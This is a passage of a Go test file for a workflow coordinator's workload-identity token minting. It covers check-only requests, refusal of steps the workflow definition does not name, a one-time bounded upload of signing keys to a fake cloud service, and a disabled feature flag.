				Audience: "https://iam.googleapis.com/" + google, GCP: &ir.GCPIdentity{PoolProvider: google},
			}, target)
		})
	}
}

// A check answers the settings alone. It comes before the first step, so also
// before the first status of a child run, and it pins no issuer. It refuses
// what the DAG does not name.
func TestMintIdentityTokenCheck(t *testing.T) {
	t.Parallel()
	f := newIdentityFixture(t)
	run := f.start(t, f.backupTask())
	for name, req := range map[string]*coordinatorv1.MintIdentityTokenRequest{
		"DAG":  {Provider: "aws", StepName: "upload"},
		"Step": {Provider: "oidc", StepName: "vault"},
		"Child": called(&coordinatorv1.MintIdentityTokenRequest{
			Provider: "oidc", StepName: "download", DagName: "restore", DagRunId: "child-1",
		}, callOf("restore", definitionIn(t, backupDAG, "restore"))),
	} {
		req.CheckOnly = true
		resp, err := run.mint(req)
		require.NoError(t, err, name)
		assert.Equal(t, req.GetProvider(), resp.GetTarget().GetProvider(), name)
		assert.Empty(t, resp.GetToken(), name)
	}
	_, err := run.mint(&coordinatorv1.MintIdentityTokenRequest{Provider: "aws", StepName: "notify", CheckOnly: true})
	assert.Equal(t, codes.PermissionDenied, status.Code(err))
	pinned, err := f.keys.Issuer(f.ctx)
	require.NoError(t, err)
	assert.Empty(t, pinned)
}

// fakeCloud is Dagu Cloud. It serves the keys that it is sent under issuer, or
// fails with err.
type fakeCloud struct {
	issuer string
	err    error
	got    []identity.JWKS
	// bounded reports whether the last upload had a deadline.
	bounded bool
}

func (*fakeCloud) LicenseID() string { return "license-1" }

func (c *fakeCloud) PublishIdentityKeys(ctx context.Context, keys identity.JWKS) (cloudconn.IdentityIssuer, error) {
	c.got = append(c.got, keys)
	_, c.bounded = ctx.Deadline()
	return cloudconn.IdentityIssuer{Issuer: c.issuer, JWKS: keys}, c.err
}

// A worker checks each identity of a run before the first step. The first check
// sends the server's keys to Dagu Cloud, so a run waits for that once, for a
// bounded time, and goes on when it fails. It pins no issuer. A run that any
// check refuses sends nothing.
func TestMintIdentityTokenUploadsKeys(t *testing.T) {
	t.Parallel()
	const ops = "labels: [workspace=ops]\n"
	for name, test := range map[string]struct {
		definition string
		// checks are those of a worker, in its order.
		checks []*coordinatorv1.MintIdentityTokenRequest
	}{
		"DAG": {backupDAG, []*coordinatorv1.MintIdentityTokenRequest{
			{Connection: "vault-ops"}, {Provider: "aws", StepName: "upload"}, {Provider: "oidc", StepName: "vault"},
		}},
		"Secret": {ops + "secrets:\n  - {name: PW, provider: vault, key: kv/pw, options: {identity: vault-ops}}\n" +
			"steps:\n  - {id: a, run: ls, identity: {oidc: my-api}}\n", []*coordinatorv1.MintIdentityTokenRequest{
			{Connection: "vault-ops"}, {Provider: "oidc", StepName: "a"},
		}},
		"Steps": {ops + "steps:\n  - {id: a, run: ls}\n  - {id: b, run: ls, identity: vault-ops}\n  - {id: c, run: ls, identity: {oidc: my-api}}\n",
			[]*coordinatorv1.MintIdentityTokenRequest{
				{Connection: "vault-ops", StepName: "b"}, {Provider: "oidc", StepName: "c"},
			}},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			f := newIdentityFixture(t)
			server := identity.Server{
				ID: identityServerID, CloudURL: "https://console.example.com",
				Licensed: func(context.Context) (bool, error) { return true, nil },
			}
			issuer, err := server.IssuerURL(identity.IssuerCloud)
			require.NoError(t, err)
			cloud := &fakeCloud{issuer: issuer, err: errors.New("no route to Dagu Cloud")}
			signer := f.h.defaults.IdentitySigner
			signer.Minter = func() (*identity.Minter, error) { return identity.NewMinter(f.keys, server), nil }
			signer.UploadKeys = cloudidentity.New(cloudidentity.Config{
				Server: server, Keys: f.keys, Cloud: cloud, State: filemonitor.NewStateStore(filepath.Join(t.TempDir(), "state.json")),
			}).UploadForRun
			task := f.backupTask()
			task.Definition, task.SourceFile = test.definition, f.writeDAG(t, "etl/backup.yaml", test.definition)
			run := f.start(t, task)
			admit := func() error {
				var errs []error
				for _, check := range test.checks {
					check.CheckOnly = true
					_, err := run.mint(check)
					errs = append(errs, err)
				}
				return errors.Join(errs...)
			}

			require.ErrorContains(t, admit(), "vault-ops")
			assert.Empty(t, cloud.got)

			f.connect(t, "vault-ops", ir.IdentityTarget{
				Provider: ir.IdentityProviderVault, Audience: "vault", Vault: &ir.VaultIdentity{Address: "https://vault.example.com", Role: "dagu"},
			})
			require.NoError(t, admit())
			assert.Len(t, cloud.got, 1)
			assert.True(t, cloud.bounded)
			assert.Contains(t, f.logs.String(), "no route to Dagu Cloud")

			cloud.err = nil
			require.NoError(t, admit())
			require.NoError(t, admit())
			assert.Len(t, cloud.got, 2, "accepted keys are not sent again")
			pinned, err := f.keys.Issuer(f.ctx)
			require.NoError(t, err)
			assert.Empty(t, pinned)
		})
	}
}

// Without workload identity a coordinator mints nothing, whatever the switch
// of the worker.
func TestMintIdentityTokenOff(t *testing.T) {
	t.Parallel()
	_, err := NewHandler(HandlerConfig{}).MintIdentityToken(t.Context(), &coordinatorv1.MintIdentityTokenRequest{Provider: "aws"})
	assert.Equal(t, codes.PermissionDenied, status.Code(err))
	assert.ErrorContains(t, err, "experimental_workload_identity")
}
